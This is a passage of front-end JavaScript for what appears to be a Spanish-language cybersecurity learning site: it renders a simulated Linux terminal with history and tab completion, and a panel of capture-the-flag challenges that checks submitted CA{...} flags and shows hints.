      const prompt = () => `<span class="pr">alumno@ciberatlas-lab</span>:<span class="pr2">${esc(S.cwd.replace(H, '~'))}</span>$ `;
      const print = (html) => { const d = document.createElement('div'); d.className = 'line'; d.innerHTML = html; term.insertBefore(d, inputRow); term.scrollTop = term.scrollHeight; };
      const inputRow = document.createElement('div'); inputRow.className = 'term-in';
      inputRow.innerHTML = `<span class="pl"></span><input id="tin" autocomplete="off" spellcheck="false" aria-label="Comando">`;
      term.appendChild(inputRow);
      const inp = inputRow.querySelector('input'), pl = inputRow.querySelector('.pl');
      const setPrompt = () => (pl.innerHTML = prompt());
      setPrompt();
      print('<span class="dim">Ubuntu 24.04.1 LTS (simulado) · Escribe "help" para ver los comandos y "retos" para los desafíos.</span>');
      let hi = -1;
      term.addEventListener('click', () => inp.focus());
      inp.addEventListener('keydown', (e) => {
        if (e.key === 'Enter') {
          const line = inp.value; inp.value = ''; hi = -1;
          print(prompt() + esc(line));
          if (!line.trim()) return;
          S.hist.push(line);
          if (line.trim() === 'clear') { [...term.querySelectorAll('.line')].forEach((n) => n.remove()); setPrompt(); return; }
          try {
            const { out, errs } = run(line);
            errs.forEach((m) => print(`<span class="err">${esc(m)}</span>`));
            if (out) print(esc(out).replace(/CA\{[^}]+\}/g, (m) => `<span class="hl">${m}</span>`));
          } catch (err) { print(`<span class="err">${esc(err.message)}</span>`); }
          setPrompt();
        } else if (e.key === 'ArrowUp') { e.preventDefault(); if (S.hist.length) { hi = hi < 0 ? S.hist.length - 1 : Math.max(0, hi - 1); inp.value = S.hist[hi]; } }
        else if (e.key === 'ArrowDown') { e.preventDefault(); if (hi >= 0) { hi = Math.min(S.hist.length, hi + 1); inp.value = S.hist[hi] || ''; if (hi >= S.hist.length) hi = -1; } }
        else if (e.key === 'Tab') {
          e.preventDefault();
          const parts = inp.value.split(' '), last = parts.pop();
          if (!parts.length) { const m = Object.keys(C).filter((k) => k.startsWith(last)); if (m.length === 1) inp.value = m[0] + ' '; else if (m.length) print(m.join('  ')); return; }
          const dir = last.includes('/') ? last.slice(0, last.lastIndexOf('/') + 1) : '', pre = last.slice(dir.length);
          const m = children(resolve(dir || '.')).map(base).filter((n) => n.startsWith(pre));
          if (m.length === 1) { const full = resolve(dir + m[0]); parts.push(dir + (m[0].includes(' ') ? `"${m[0]}"` : m[0]) + (FS.get(full).t === 'd' ? '/' : '')); inp.value = parts.join(' '); }
          else if (m.length) print(m.join('  '));
        }
      });
      // Panel de retos
      const box = el.querySelector('#retos');
      const renderRetos = () => {
        const done = RETOS.filter((_, i) => P.retos['t' + (i + 1)]).length;
        el.querySelector('#rcount').textContent = `${done}/${RETOS.length}`;
        box.innerHTML = RETOS.map((r, i) => {
          const id = 't' + (i + 1), ok = P.retos[id];
          return `<div class="reto ${ok ? 'done' : ''}"><h4>${ok ? '✔' : i + 1 + '.'} ${esc(r[0])}</h4><p>${esc(r[1])}</p>
            ${ok ? `<p class="ok-txt small">Resuelto: <code>${esc(r[3])}</code></p>` : `<div class="row"><input class="input" style="flex:1;padding:6px 10px" data-i="${i}" placeholder="CA{...}" aria-label="Bandera del reto ${i + 1}"><button class="btn small" data-i="${i}">Enviar</button></div>
            <details><summary>Pista</summary>${esc(r[2])}</details>`}</div>`;
        }).join('');
        box.querySelectorAll('button[data-i]').forEach((b) => (b.onclick = () => {
          const i = +b.dataset.i, v = box.querySelector(`input[data-i="${i}"]`).value.trim();
          if (v === RETOS[i][3]) { P.retos['t' + (i + 1)] = 1; CA.save(); CA.toast(`🏁 ¡Reto ${i + 1} resuelto!`); renderRetos(); }
          else CA.toast('Esa no es la bandera. Revisa mayúsculas y llaves: CA{...}');
        }));
        box.querySelectorAll('input[data-i]').forEach((x) => x.addEventListener('keydown', (e) => { if (e.key === 'Enter') box.querySelector(`button[data-i="${x.dataset.i}"]`).click(); }));
      };
      renderRetos();
      setTimeout(() => inp.focus(), 50);
    },
  });
})();
